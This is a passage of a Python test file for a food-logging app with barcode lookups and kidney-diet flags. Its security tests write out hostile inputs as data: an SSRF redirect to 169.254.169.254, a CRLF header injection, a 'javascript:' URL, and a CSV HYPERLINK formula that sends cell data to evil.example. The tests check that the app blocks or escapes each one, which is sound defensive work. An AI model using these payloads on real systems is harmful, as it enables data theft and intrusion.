    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        r = c.post("/api/foods/barcode", json={"code": "049000028911"})
        assert r.status_code == 502 and "busy" not in r.text
    assert len(calls) == 2


def test_upstream_429_pauses_the_bucket(tmp_path, foods_json, monkeypatch) -> None:
    _patch_upstreams(monkeypatch)
    monkeypatch.setattr(barcode, "off_transport", lambda: httpx2.MockTransport(lambda r: httpx2.Response(429, text="slow")))
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        r = c.post("/api/foods/barcode", json={"code": "049000028911"})
        assert r.status_code == 429 and r.headers["Retry-After"] == "60"
        r = c.post("/api/foods/barcode", json={"code": "3017624010701"})
        assert r.status_code == 429


def test_blocked_upstream_address_is_a_502(tmp_path, foods_json, monkeypatch) -> None:
    """A DNS answer pointing at cloud metadata is refused by the SSRF-checked transport."""
    monkeypatch.setattr(egress, "system_resolver", lambda host, port: ["169.254.169.254"])
    for name in ("http_proxy", "https_proxy", "all_proxy", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setattr(httpx2.HTTPTransport, "handle_request", lambda self, request: pytest.fail("connected"))
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        r = c.post("/api/foods/barcode", json={"code": "049000028911"})
        assert r.status_code == 502 and "169.254" not in r.text


def test_refresh_at_most_once_a_day(world: World, fake_clock: FakeClock) -> None:
    world.scan("049000028911")
    assert len(world.off.requests) == 1
    assert world.scan("049000028911", refresh=True).status_code == 200
    assert len(world.off.requests) == 1  # fetched less than a day ago: the cache answers
    fake_clock.advance(hours=25)
    assert world.scan("049000028911", refresh=True).status_code == 200
    assert len(world.off.requests) == 2


def test_off_base_url_and_contact_are_used(tmp_path, foods_json, monkeypatch) -> None:
    off_replay, _ = _patch_upstreams(monkeypatch)
    seen: list[httpx2.Request] = []

    def handler(request: httpx2.Request) -> httpx2.Response:
        seen.append(request)
        return httpx2.Response(200, json=load("off", "nutella_v3.4")["body"])

    monkeypatch.setattr(barcode, "off_transport", lambda: httpx2.MockTransport(handler))
    settings = make_settings(tmp_path, foods_json, off_base_url="https://world.openfoodfacts.net")
    with signed_in_client(settings, base_url=HTTPS_URL) as c:
        enable_off(c)
        assert c.patch("/api/admin/settings", json={"food.off_contact": "admin@example.org"}).status_code == 200
        assert c.post("/api/foods/barcode", json={"code": "3017624010701"}).status_code == 200
    assert seen[0].url.host == "world.openfoodfacts.net"
    assert seen[0].headers["User-Agent"].endswith("(admin@example.org)")


def test_off_contact_cannot_inject_headers(world: World) -> None:
    r = world.client.patch("/api/admin/settings", json={"food.off_contact": "me@example.org\r\nX-Evil: 1"})
    assert r.status_code == 400


# --------------------------------------------------------------------------- #
# Own foods, isolation and the cross-user oracle (§9 B7, B8)
# --------------------------------------------------------------------------- #


def test_own_custom_food_wins_and_is_never_shared(world: World) -> None:
    body = {"name": "Grandma's cola", "serving_desc": "1 glass", "serving_g": 250, "nutrients": {"potassium_mg": 20},
            "gtin": "049000028911"}
    mine = world.client.post("/api/foods", json=body)
    assert mine.status_code == 201 and mine.json()["gtin"] == "00049000028911"
    r = world.scan("0049000028911", "ean_13")
    assert r.status_code == 200 and r.json()["source"] == "local" and r.json()["food"]["id"] == mine.json()["id"]
    assert r.json()["attribution"] is None
    assert world.calls() == 0
    sam = add_user(world.client, "sam")
    assert sam.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200
    theirs = world.scan("049000028911", client=sam)
    assert theirs.status_code == 200 and theirs.json()["source"] == "off"
    assert theirs.json()["food"]["id"] != mine.json()["id"]  # never the other person's custom food


def test_cached_and_new_answers_look_the_same(world: World) -> None:
    first = world.scan("049000028911")
    sam = add_user(world.client, "sam")
    assert sam.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200
    calls = world.calls()
    second = world.scan("049000028911", client=sam)
    assert world.calls() == calls  # served from the instance cache
    assert first.status_code == second.status_code == 200
    assert set(first.json()) == set(second.json()) and first.json()["source"] == second.json()["source"] == "off"
    assert second.json()["food"]["id"] == first.json()["food"]["id"]  # one shared row
    hits = sam.get("/api/foods", params={"q": "diet coke"}).json()["foods"]
    assert [h["id"] for h in hits] == [first.json()["food"]["id"]]


def test_a_person_without_access_learns_nothing_from_the_cache(world: World) -> None:
    world.scan("049000028911")
    sam = add_user(world.client, "sam")  # has not agreed to Open Food Facts
    r = world.scan("049000028911", client=sam)
    assert r.status_code == 503 and r.json()["reason"] == "not_configured"
    assert "food" not in r.json()
    assert sam.get("/api/foods", params={"q": "diet coke"}).json()["foods"] == []


def test_deleting_a_shared_food_removes_only_the_link(world: World) -> None:
    food = world.scan("049000028911").json()["food"]
    assert world.client.delete(f"/api/foods/{food['id']}").status_code == 204
    assert world.client.get("/api/foods", params={"q": "diet coke"}).json()["foods"] == []
    calls = world.calls()
    again = world.scan("049000028911")  # the cache answers and the link comes back
    assert again.status_code == 200 and again.json()["food"]["id"] == food["id"] and world.calls() == calls


# --------------------------------------------------------------------------- #
# Hand-entered products keep the barcode (R1, R6, R8)
# --------------------------------------------------------------------------- #


def test_quick_add_keeps_the_barcode_and_scans_the_ingredients(world: World) -> None:
    r = world.client.post("/api/log/quick", json={
        "date": DAY, "meal": "lunch", "name": "Deli turkey", "serving_g": 56, "nutrients": {"sodium_mg": 480},
        "gtin": "0099999999990", "ingredients_text": "turkey, water, potassium lactate, sodium phosphate"})
    assert r.status_code == 201, r.text
    food = world.client.get(f"/api/foods/{r.json()['food_id']}").json()
    assert food["gtin"] == "00099999999990"
    assert {"potassium_additive", "phosphate_additive"} <= set(food["flags"])
    assert food["additives"] == ["e339", "e326"]
    assert [w for w in food["warnings"] if w["flag"] == "potassium_additive"][0]["level"] == "medium"
    found = world.scan("0099999999990")
    assert found.status_code == 200 and found.json()["source"] == "local" and found.json()["food"]["id"] == food["id"]
    assert world.calls() == 0


def test_bad_gtin_on_a_hand_entered_food(world: World) -> None:
    r = world.client.post("/api/foods", json={"name": "x", "serving_desc": "1", "serving_g": 1, "gtin": "049000028912"})
    assert r.status_code == 400 and "gtin" in r.json()["detail"]


def test_typed_salt_substitute_is_avoid_ckd(world: World) -> None:
    r = world.client.post("/api/foods", json={"name": "My salt", "serving_desc": "1/4 tsp", "serving_g": 1.4,
                                              "ingredients_text": "Potassium chloride, silicon dioxide"})
    food = r.json()
    assert "avoid_ckd" in food["flags"] and food["kidney_rating"] == "red"
    assert food["kidney_notes"].startswith("AVOID with kidney disease")


def test_editing_keeps_the_barcode_when_an_old_client_leaves_it_out(world: World) -> None:
    food = world.client.post("/api/foods", json={"name": "Snack", "serving_desc": "1", "serving_g": 30, "gtin": "96385074",
                                                 "ingredients_text": "corn, salt"}).json()
    r = world.client.put(f"/api/foods/{food['id']}", json={"name": "Snack bar", "serving_desc": "1", "serving_g": 30})
    assert r.json()["gtin"] == "00000096385074" and r.json()["ingredients_text"] == "corn, salt"
    r = world.client.put(f"/api/foods/{food['id']}", json={"name": "Snack bar", "serving_desc": "1", "serving_g": 30, "gtin": None,
                                                         "ingredients_text": "corn, sodium phosphate"})
    assert r.json()["gtin"] is None and "phosphate_additive" in r.json()["flags"]


def test_a_corrected_food_wins_every_later_scan_and_search(world: World) -> None:
    """Owner, 2026-12-25: "we need a option to correct an item nutrients". The page copies the food and saves the numbers from the
    label (js/views/add.js saveFix). Neither database is asked for it again, so nothing overwrites it; search shows one food."""
    shared = world.scan("049000028911").json()["food"]
    copy = world.client.post(f"/api/foods/{shared['id']}/copy").json()
    fixed = {**{k: copy[k] for k in ("name", "brand", "category", "serving_desc", "serving_g", "flags", "kidney_notes", "gtin", "ingredients_text")},
             "nutrients": {**copy["nutrients"], "sodium_mg": 41}}
    assert world.client.put(f"/api/foods/{copy['id']}", json=fixed).status_code == 200
    calls = world.calls()
    for refresh in (False, True):
        again = world.scan("049000028911", refresh=refresh)
        assert again.status_code == 200 and again.json()["source"] == "local", again.text
        assert again.json()["food"]["id"] == copy["id"] and again.json()["food"]["nutrients"]["sodium_mg"] == 41
        assert again.json()["warning"] is None
    assert world.calls() == calls
    assert [f["id"] for f in world.client.get("/api/foods", params={"q": "diet coke"}).json()["foods"]] == [copy["id"]]


def test_copy_of_a_scanned_food_keeps_barcode_and_licence(world: World) -> None:
    shared = world.scan("049000028911").json()["food"]
    copy = world.client.post(f"/api/foods/{shared['id']}/copy").json()
    assert copy["source"] == "custom" and copy["gtin"] == shared["gtin"]
    assert copy["source_license"] == "ODbL-1.0" and copy["source_url"] == shared["source_url"]
    assert copy["quality"] == [] and copy["additives"] == ["e338"]
    r = world.scan("049000028911")
    assert r.json()["source"] == "local" and r.json()["food"]["id"] == copy["id"]
    assert r.json()["attribution"]["license"] == "ODbL-1.0"  # the copy still carries the ODbL notice
    assert r.json()["warning"].startswith(off.WARNING)


@pytest.mark.parametrize("edited", [False, True])
def test_an_own_copy_gives_way_to_usda_unless_the_person_edited_it(world: World, edited: bool) -> None:
    shared = world.scan("0028400161909").json()["food"]
    copy = world.client.post(f"/api/foods/{shared['id']}/copy").json()
    if edited:
        body = {k: copy[k] for k in ("name", "brand", "category", "serving_desc", "serving_g", "nutrients", "flags", "gtin")}
        assert world.client.put(f"/api/foods/{copy['id']}", json={**body, "name": "My chips"}).status_code == 200
    assert world.client.put("/api/admin/keys/usda", json={"api_key": USDA_KEY}).status_code in (200, 204)
    body = world.scan("0028400161909").json()
    if edited:
        assert body["food"]["id"] == copy["id"] and body["warning"] is None and world.usda.requests == []
    else:
        assert body["source"] == "usda" and body["food"]["fdc_id"] == 1458203
        assert world.client.get(f"/api/foods/{copy['id']}").json()["hidden"] is True  # past entries can still read it


# --------------------------------------------------------------------------- #
# Untrusted product text (§9 B3, B4)
# --------------------------------------------------------------------------- #


def test_payload_text_is_cleaned_and_urls_never_copied(tmp_path, foods_json, monkeypatch) -> None:
    _patch_upstreams(monkeypatch)
    doc = load("off", "diet_coke_v3.4")["body"]
    product = dict(doc["product"], product_name="Diet​ Co‮ke‬", url="javascript:alert(1)",
                   image_url="https://images.openfoodfacts.org/x.jpg",
                   ingredients_text_en="carbonated water, phos­phoric acid, potassium​ lactate")
    product["additives_tags"] = []
    monkeypatch.setattr(barcode, "off_transport", lambda: httpx2.MockTransport(
        lambda r: httpx2.Response(200, json={**doc, "product": product})))
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        food = c.post("/api/foods/barcode", json={"code": "049000028911"}).json()["food"]
    assert food["name"] == "Diet Coke"
    assert food["source_url"] == "https://world.openfoodfacts.org/product/0049000028911"
    assert "javascript" not in json.dumps(food) and "images.openfoodfacts" not in json.dumps(food)
    assert {"phosphate_additive", "potassium_additive"} <= set(food["flags"])  # invisible characters did not hide them


# --------------------------------------------------------------------------- #
# Exports carry the licence (R6, §9 B2)
# --------------------------------------------------------------------------- #


def test_csv_export_has_source_and_licence(world: World) -> None:
    food = world.scan("049000028911").json()["food"]
    world.client.post("/api/log", json={"date": DAY, "meal": "lunch", "food_id": food["id"]})
    rows = list(csv.reader(io.StringIO(world.client.get("/api/log/export.csv").text)))
    header = rows[0]
    assert header[-2:] == ["source", "source_license"]
    row = dict(zip(header, rows[1]))
    assert row["source"] == "off" and row["source_license"] == "ODbL-1.0"


def test_formula_like_product_names_are_escaped_in_csv(tmp_path, foods_json, monkeypatch) -> None:
    _patch_upstreams(monkeypatch)
    doc = load("off", "diet_coke_v3.4")["body"]
    evil = dict(doc["product"], product_name='=HYPERLINK("https://evil.example/?d="&A2,"Banana")')
    monkeypatch.setattr(barcode, "off_transport", lambda: httpx2.MockTransport(lambda r: httpx2.Response(200, json={**doc, "product": evil})))
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        food = c.post("/api/foods/barcode", json={"code": "049000028911"}).json()["food"]
        c.post("/api/log", json={"date": DAY, "meal": "lunch", "food_id": food["id"]})
        rows = list(csv.reader(io.StringIO(c.get("/api/log/export.csv").text)))
    assert rows[1][5].startswith("'=HYPERLINK(")


def test_export_archive(world: World) -> None:
    food = world.scan("049000028911").json()["food"]
    world.client.post("/api/log", json={"date": DAY, "meal": "lunch", "food_id": food["id"]})
    r = world.client.get("/api/me/export.zip")
    assert r.status_code == 200
    archive = zipfile.ZipFile(io.BytesIO(r.content))
    log_rows = list(csv.reader(io.StringIO(archive.read("log.csv").decode())))
    assert log_rows[0].count("source") == 1 and log_rows[0][-2:] == ["source", "source_license"]
    foods_rows = list(csv.reader(io.StringIO(archive.read("foods.csv").decode())))
    linked = dict(zip(foods_rows[0], foods_rows[1]))
    assert linked["gtin"] == "00049000028911" and linked["source_license"] == "ODbL-1.0"
    assert "Open Database License" in archive.read("README.txt").decode()
    data = json.loads(archive.read("export.json"))
    assert [f["id"] for f in data["linked_foods"]] == [food["id"]]


def test_account_deletion_keeps_product_data_but_not_the_link(world: World) -> None:
    sam = add_user(world.client, "sam")
    assert sam.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200
    food = world.scan("049000028911", client=sam).json()["food"]
    from app.db import connect

    db_path = world.client.app.state.settings.db_path
    r = sam.request("DELETE", "/api/me", json={"password": "quiet-harbour-lantern-58", "confirm": "DELETE"})
    assert r.status_code == 204, r.text
    conn = connect(db_path)
    assert conn.execute("SELECT COUNT(*) FROM user_food_links WHERE food_id = ?", (food["id"],)).fetchone()[0] == 0
    assert conn.execute("SELECT COUNT(*) FROM foods WHERE id = ?", (food["id"],)).fetchone()[0] == 1
    assert conn.execute("SELECT COUNT(*) FROM barcode_cache").fetchone()[0] == 1
    conn.close()


# --------------------------------------------------------------------------- #
# Maintenance commands
# --------------------------------------------------------------------------- #


def test_remap_barcodes_reruns_the_mapping_without_the_network(world: World, monkeypatch) -> None:
    from app import admin
    from app.db import connect

    food = world.scan("049000028911").json()["food"]
    db_path = world.client.app.state.settings.db_path
    conn = connect(db_path)
    conn.execute("UPDATE foods SET name = 'stale', flags_json = '[]' WHERE id = ?", (food["id"],))
    conn.commit()
    conn.close()
    calls = world.calls()
    out = io.StringIO()
    assert admin.main(["--db", str(db_path), "remap-barcodes"], out=out) == 0
    assert "1 food rows updated" in out.getvalue()
    assert world.calls() == calls
    refreshed = world.client.get(f"/api/foods/{food['id']}").json()
    assert refreshed["name"] == "Diet Coke Soft Drink" and "phosphate_additive" in refreshed["flags"]
    out = io.StringIO()
    assert admin.main(["--db", str(db_path), "purge-barcode-cache"], out=out) == 0
    assert "0 expired" in out.getvalue()


def test_refresh_without_an_answer_keeps_the_food_the_person_has(world: World, fake_clock: FakeClock, monkeypatch) -> None:
    food = world.scan("049000028911").json()["food"]
    monkeypatch.setattr(barcode, "off_step", lambda *args: barcode.OffOutcome("error"))
    fake_clock.advance(hours=25)
    r = world.scan("049000028911", refresh=True)
    assert r.status_code == 200 and r.json()["food"]["id"] == food["id"]


def test_assemble_takes_usda_and_never_mixes() -> None:
    from app import foods as foods_mod, off as off_mod
    from app.barcode import OffOutcome, UsdaOutcome, assemble

    gtin = "00028400161909"
    om = off_mod.map_product(load("off", "lays_1125oz_v3.4")["body"]["product"], gtin)
    um = foods_mod.map_usda_record(load("usda", "food_1458203")["body"], 1458203)
    um.kwargs["nutrients"]["calcium_mg"] = None
    both = assemble(gtin, OffOutcome("found", om), UsdaOutcome("found", 1458203, um))
    assert both is not None and both.source == "usda" and both.fdc_id == 1458203
    assert both.kwargs["nutrients"]["potassium_mg"] == 390 and both.kwargs["nutrients"]["calcium_mg"] is None
    assert both.provenance.source_license == "CC0-1.0" and "crowd_sourced" not in both.provenance.quality
    backup = assemble(gtin, OffOutcome("found", om), UsdaOutcome("not_found"))
    assert backup is not None and backup.source == "off" and backup.provenance.quality[0] == "crowd_sourced"
    assert assemble(gtin, OffOutcome("not_found"), UsdaOutcome("not_found")) is None


def test_numbers_of_hundreds_of_digits_from_open_food_facts_are_no_value(world: World) -> None:
    code = _synthetic_off(world, "01234567891", {
        "product_name": "Huge numbers", "serving_quantity": 10**400, "serving_quantity_unit": "g", "nova_group": 10**400,
        "nutriments": {"energy-kcal_100g": 10**400, "proteins_100g": 2}})
    r = world.scan(code)
    assert r.status_code == 200, r.text
    food = r.json()["food"]
    assert food["nutrients"]["calories_kcal"] is None and food["nutrients"]["protein_g"] == 2 and food["serving_g"] == 100


def test_a_usda_record_of_the_wrong_shape_is_a_failed_lookup(world_only_usda: World, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(foods_module, "usda_find_by_gtin", lambda gtin14, *a, **k: (4242, {"description": "x", "foodPortions": 5}))
    r = world_only_usda.scan("028400421584", "upc_a")
    assert r.status_code == 502, r.text
    with sqlite3.connect(world_only_usda.client.app.state.settings.db_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM barcode_cache").fetchone()[0] == 0  # not kept


# --- Numbers typed wrong into Open Food Facts (owner, 2026-12-26) ------------------------------------------------ #

SHAKE = {"calories_kcal": 157.8, "carbs_g": 3.9, "protein_g": 29.6, "fat_g": 2.9, "sodium_mg": 0, "potassium_mg": 1041, "phosphorus_mg": None,
         "calcium_mg": 2115}


def test_a_whole_servings_minerals_in_the_per_100_box_are_doubted():
    """The label says 320 mg of potassium and 650 mg of calcium in the 325 mL shake."""
    codes = off.doubtful(SHAKE, 325.3, "water, milk protein, salt", True)
    assert codes == ["whole_serving:potassium_mg", "whole_serving:calcium_mg", "sodium_zero"]
    right = {**SHAKE, "sodium_mg": 230, "potassium_mg": 320, "calcium_mg": 650}
    assert off.doubtful(right, 325.3, "water, milk protein, salt", True) == []
    assert off.doubtful({**SHAKE, "sodium_mg": 230}, 325.3, None, False) == []  # only US labels round this way


def test_a_food_saved_before_the_check_is_put_right_once(client):
    foods = foods_module
    conn = sqlite3.connect(client.app.state.settings.db_path)
    conn.row_factory = sqlite3.Row
    food_id = foods.insert_food(conn, source="off", name="Chocolate", brand="Premier Protein", category=None, serving_desc="1 shake",
                                serving_g=325.3, nutrients=SHAKE, flags=[], kidney_notes=None,
                                provenance=foods.Provenance(gtin="00643843805984", source_license="ODbL-1.0", ingredients_text="water, salt",
                                                            quality=("crowd_sourced", "ml_as_g", "phosphorus_unknown")))
    conn.commit()
    assert barcode.recheck_off(conn) == 1
    row = conn.execute("SELECT * FROM foods WHERE id = ?", (food_id,)).fetchone()
    assert (row["sodium_mg"], row["potassium_mg"], row["calcium_mg"]) == (None, 320, 650)
    assert row["protein_g"] == 29.6
    assert barcode.recheck_off(conn) == 0
    conn.close()


def test_a_us_packaged_food_shows_the_numbers_on_its_label():
    """160 calories on the front of the shake; USDA's 46 in 100 mL gave 159 and Open Food Facts' 48.5 gave 158."""
    from app.nutrients import as_printed

    usda = {"calories_kcal": 159, "protein_g": 30.0, "carbs_g": 5.0, "fiber_g": 3.1, "sodium_mg": 190, "potassium_mg": 321, "calcium_mg": 649,
            "phosphorus_mg": 548.55, "fat_g": 3.0, "sat_fat_g": 1.0, "sugar_g": 1.0, "fluid_ml": 345}
    assert as_printed(usda) == {**usda, "calories_kcal": 160, "fiber_g": 3, "potassium_mg": 320, "calcium_mg": 650, "phosphorus_mg": 550}
    assert as_printed(as_printed(usda)) == as_printed(usda)
    assert as_printed({"carbs_g": 0.4, "sodium_mg": 3, "protein_g": 1.4, "potassium_mg": None}) == {
        "carbs_g": 0.4, "sodium_mg": 3, "protein_g": 1.4, "potassium_mg": None}


def test_a_whole_container_shows_what_it_holds():
    """A US label counts a fluid ounce as 30 mL; the bottle holds 29.57."""
    size = foods_module.container_ml
    assert size(345.0, "1 Shake (11.5 fl oz) (345 mL)") == (340.0, "1 Shake (11.5 fl oz) (340 mL)")
    assert size(360.0, "1 CAN (12 FL OZ) (360 mL)") == (355.0, "1 CAN (12 FL OZ) (355 mL)")
    for right in ((355.0, "1 can (12 fl oz) (355 mL)"), (240.0, "1 cup (8 fl oz) (240 mL)"), (240.0, "8 fl oz (240 mL)"), (28.0, "1 bottle (28 g)")):
        assert size(*right) is None


def test_a_usda_food_saved_earlier_gets_its_label_numbers_once(client):
    conn = sqlite3.connect(client.app.state.settings.db_path)
    conn.row_factory = sqlite3.Row
    nutrients = {"calories_kcal": 159, "carbs_g": 5.0, "potassium_mg": 321}
    common = dict(name="Shake", brand=None, category=None, serving_desc="1 shake", serving_g=345.0, nutrients=nutrients, flags=[], kidney_notes=None)
    made = foods_module.insert_food(conn, source="usda", fdc_id=2622653, provenance=foods_module.Provenance(gtin="00643843717157"), **common)
    plain = foods_module.insert_food(conn, source="usda", fdc_id=171, **common)  # not a packaged food: USDA's own measurements stay
    bottle = foods_module.insert_food(conn, source="usda", fdc_id=172, provenance=foods_module.Provenance(
        gtin="00643843717157", quality=["ml_as_g"]), **{**common, "serving_desc": "1 Shake (11.5 fl oz) (345 mL)", "flags": ["counts_as_fluid"],
                                                       "nutrients": {"calories_kcal": 160, "fluid_ml": 345}})
    conn.commit()
    assert barcode.recheck_printed(conn) == 2
    assert tuple(conn.execute("SELECT serving_g, serving_desc, fluid_ml, calories_kcal FROM foods WHERE id = ?", (bottle,)).fetchone()) == (
        340, "1 Shake (11.5 fl oz) (340 mL)", 340, 160)
    get = lambda i: tuple(conn.execute("SELECT calories_kcal, potassium_mg FROM foods WHERE id = ?", (i,)).fetchone())  # noqa: E731
    assert (get(made), get(plain)) == ((160, 320), (159, 321))
    assert barcode.recheck_printed(conn) == 0
    conn.close()


SHAKE_CODE = "0643843805984"
# The Costco carton as Open Food Facts had it on 2026-12-26: the label's own numbers are in a column for one serving, which API 3.4 leaves out.
SHAKE_PRODUCT = {
    "code": SHAKE_CODE, "product_name": "Chocolate", "brands": "Premier Protein", "countries_tags": ["en:united-states"],
    "serving_size": "1 shake (11 fl oz)", "serving_quantity": 325, "serving_quantity_unit": "ml", "nutrition_data_per": "100g",
    "categories_tags": ["en:beverages", "en:dehydrated-beverages", "en:milk-powders"],
    "ingredients_text": "Filtered water, milk protein concentrate, cocoa powder, salt",
    "nutriments": {"energy-kcal_100g": 48.5, "proteins_100g": 9.1, "fat_100g": 0.9, "saturated-fat_100g": 0.3, "carbohydrates_100g": 1.2,
                   "fiber_100g": 0.64, "sugars_100g": 0.32, "sodium_100g": 7.37557e-08, "potassium_100g": 0.32, "calcium_100g": 0.65},
}
SHAKE_COLUMN = {"energy-kcal": 160, "proteins": 30, "fat": 3, "saturated-fat": 1, "carbohydrates": 4, "fiber": 2, "sugars": 1, "sodium": 0.23,
                "potassium": 0.32, "calcium": 0.65}
SHAKE_LABEL = {"calories_kcal": 160, "protein_g": 30, "fat_g": 3, "sat_fat_g": 1, "carbs_g": 4, "fiber_g": 2, "sugar_g": 1, "sodium_mg": 230,
               "potassium_mg": 320, "calcium_mg": 650, "fluid_ml": 325}


def _shake_site(answers_label: list[bool]):
    def answer(request: httpx2.Request) -> httpx2.Response:
        if request.url.path.startswith("/api/v3.6/"):
            if not answers_label[0]:
                return httpx2.Response(503, text="busy")
            nutrients = {name: {"value": value, "unit": "kcal" if name == "energy-kcal" else "g"} for name, value in SHAKE_COLUMN.items()}
            sets = [{"source": "packaging", "per": "serving", "per_quantity": 325, "preparation": "as_sold", "nutrients": nutrients}]
            return httpx2.Response(200, json={"status": "success", "product": {"nutrition": {"input_sets": sets}}})
        return httpx2.Response(200, json={"status": "success", "product": SHAKE_PRODUCT})
    return httpx2.MockTransport(answer)


def test_the_shake_reads_as_its_label_in_every_number(world: World, monkeypatch) -> None:
    monkeypatch.setattr(barcode, "off_transport", lambda: _shake_site([True]))
    food = world.scan(SHAKE_CODE, "ean_13").json()["food"]
    assert {key: food["nutrients"][key] for key in SHAKE_LABEL} == SHAKE_LABEL
    assert "counts_as_fluid" in food["flags"]
    assert not [q for q in food["quality"] if q["code"].startswith(("whole", "per_serving", "sodium"))]


def test_a_food_saved_without_its_label_column_is_asked_about_at_the_next_scan(world: World, fake_clock: FakeClock, monkeypatch) -> None:
    up = [False]
    monkeypatch.setattr(barcode, "off_transport", lambda: _shake_site(up))
    first = world.scan(SHAKE_CODE, "ean_13").json()["food"]
    # Without the column: the minerals are the serving's, with a note that names them; the sodium cannot be known.
    assert (first["nutrients"]["potassium_mg"], first["nutrients"]["calcium_mg"], first["nutrients"]["fiber_g"]) == (320, 650, 2)
    assert first["nutrients"]["sodium_mg"] is None
    note = next(q["message"] for q in first["quality"] if q["code"] == "per_serving")
    assert note.endswith("Check it against the package: potassium, calcium.")
    up[0] = True
    fake_clock.advance(minutes=11)
    again = world.scan(SHAKE_CODE, "ean_13").json()["food"]
    assert again["id"] == first["id"]
    assert {key: again["nutrients"][key] for key in SHAKE_LABEL} == SHAKE_LABEL


def test_the_label_column_is_used_only_when_it_fits_the_record() -> None:
    sets = lambda kcal, size: {**SHAKE_PRODUCT, "nutrition": {"input_sets": [  # noqa: E731
        {"source": "packaging", "per": "serving", "per_quantity": size, "preparation": "as_sold",
         "nutrients": {"energy-kcal": {"value": kcal, "unit": "kcal"}, "proteins": {"value": 9.1, "unit": "g"}}}]}}
    for kcal, size in ((48.5, 325), (160, 240)):
        assert off.map_product(sets(kcal, size), "00643843805984").nutrients["protein_g"] == 30


def test_a_macro_typed_wrong_for_the_serving_gives_way_to_the_one_that_fits_the_calories() -> None:
    def shake(**changed: float) -> off.Mapped:
        nutrients = {name: {"value": v, "unit": "kcal" if name == "energy-kcal" else "g"} for name, v in {**SHAKE_COLUMN, **changed}.items()}
        sets = [{"source": "packaging", "per": "serving", "per_quantity": 325, "preparation": "as_sold", "nutrients": nutrients}]
        return off.map_product({**SHAKE_PRODUCT, "nutrition": {"input_sets": sets}}, "00643843805984")

    # The real page on 2026-12-26: 1 g of fat for the serving, 0.9 g in 100 g, and 3 g on the label.
    wrong = shake(fat=1)
    assert {key: wrong.nutrients[key] for key in SHAKE_LABEL} == SHAKE_LABEL
    assert "two_amounts:fat_g" in wrong.quality
    assert off.quality_items(["two_amounts:fat_g"])[0]["message"].endswith("Check it against the package: fat.")
    assert not [code for code in shake().quality if code.startswith("two_amounts")]


def test_a_drink_is_a_drink_and_a_powder_is_not() -> None:
    powder = {**SHAKE_PRODUCT, "ingredients_text": "Whey protein, cocoa, salt"}
    assert off.is_liquid(SHAKE_PRODUCT, SHAKE_PRODUCT["categories_tags"]) and not off.is_liquid(powder, powder["categories_tags"])


def test_a_usda_food_has_the_brand_on_the_package(client):
    """A report, 2026-12-26: One Degree's oats were shown as "Morgan Wholesale Building Material, Co.", who the barcode is registered to."""
    record = {"description": "SPROUTED ROLLED OATS", "brandOwner": "Morgan Wholesale Building Material, Co.", "brandName": "ONE DEGREE ORGANIC FOODS",
              "servingSize": 35, "servingSizeUnit": "g", "householdServingFullText": "1/3 cup", "foodNutrients": []}
    assert foods_module.map_usda_record(record, 9).kwargs["brand"] == "ONE DEGREE ORGANIC FOODS"
    assert foods_module.brand_of({"brandOwner": "Acme"}) == "Acme"
    conn = sqlite3.connect(client.app.state.settings.db_path)
    conn.row_factory = sqlite3.Row
    made = foods_module.insert_food(conn, source="usda", fdc_id=9, name="Oats", brand=record["brandOwner"], category=None, serving_desc="1/3 cup (35 g)",
                                    serving_g=35.0, nutrients={}, flags=[], kidney_notes=None, provenance=foods_module.Provenance(gtin="00643843717157"))
    barcode.cache_put(conn, "00643843717157", "usda", "found", {"fdc_id": 9, "record": record})
    assert barcode.recheck_brands(conn) == 1
    assert conn.execute("SELECT brand FROM foods WHERE id = ?", (made,)).fetchone()[0] == "ONE DEGREE ORGANIC FOODS"
    assert barcode.recheck_brands(conn) == 0
    conn.close()
